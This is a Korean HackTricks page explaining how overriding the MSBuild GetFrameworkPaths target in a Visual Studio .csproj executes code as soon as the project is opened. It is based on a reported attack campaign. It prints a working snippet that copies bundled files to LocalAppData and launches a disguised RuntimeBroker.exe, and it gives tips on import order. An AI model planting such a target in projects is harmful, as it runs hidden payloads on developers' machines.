# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Visual Studio 프로젝트 디자인 타임 MSBuild 실행

{{#include ../banners/hacktricks-training.md}}

Visual Studio에서 C# 프로젝트를 여는 것은 단순히 내용을 읽는 작업이 아닙니다. 디자인 타임 빌드는 개발자가 빌드 또는 실행을 선택하기 **전에** IntelliSense, 참조 및 디버깅을 초기화하기 위해 이름이 지정된 MSBuild 대상을 호출합니다. `GetFrameworkPaths`는 이러한 대상 중 하나입니다. 이 대상을 재정의하는 프로젝트는 별도의 페이로드 클릭 없이도 프로젝트를 로드하는 과정에서 사용자 컨텍스트의 코드 실행을 유발할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

보고된 프로젝트는 리소스 파일을 선언한 다음, 대체 대상 안에서 `MakeDir`, `Copy` 및 `Exec`를 사용해 같은 디렉터리에 있는 페이로드를 배치하고 실행했습니다. 이 축약된 발췌문은 원문의 그림 6에 나온 실행 경로를 보존합니다. 이 코드는 독립 실행형 XML 파일이 아니라 `.csproj` 안에 있어야 합니다.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**가져오기 순서가 중요합니다:** MSBuild는 대상의 *마지막* 정의를 사용합니다. 프로젝트 파일에 작성된 대상이 나중에 가져온 파일에서 다시 정의될 경우, Microsoft 대상을 반드시 대체한다고 볼 수는 없습니다. `<Project Sdk="...">`를 사용하는 SDK 스타일 프로젝트는 프로젝트 본문 뒤에서 SDK 대상을 암시적으로 가져오므로, 이 정확한 재정의가 모든 프로젝트에서 작동한다고 가정하지 말고 평가된 가져오기 순서를 확인하세요. `MSBuild.exe -preprocess:expanded.xml project.csproj`는 프로젝트를 빌드하지 않고 가져온 파일을 확장하므로, 실제로 적용되는 대상 정의를 찾는 데 도움이 됩니다.<sup>[[3]](#references)[[4]](#references)</sup>

이는 개발자 프로젝트의 코드 실행 표면이지, VSIX 확장 설치도 아니며 그 자체로 권한 상승을 의미하지도 않습니다. 배치된 실행 파일이 악성 인접 `.exe.config` 또는 DLL을 사용하는 경우, [AppDomainManager 하이재킹 및 DLL 사이드로딩](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/)을 계속 살펴보세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Unit 42 - 블라인더 터널 캠페인, 이라크 기반 시설 겨냥](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Visual Studio 통합(MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - MSBuild 대상](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - MSBuild 명령줄 참조](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
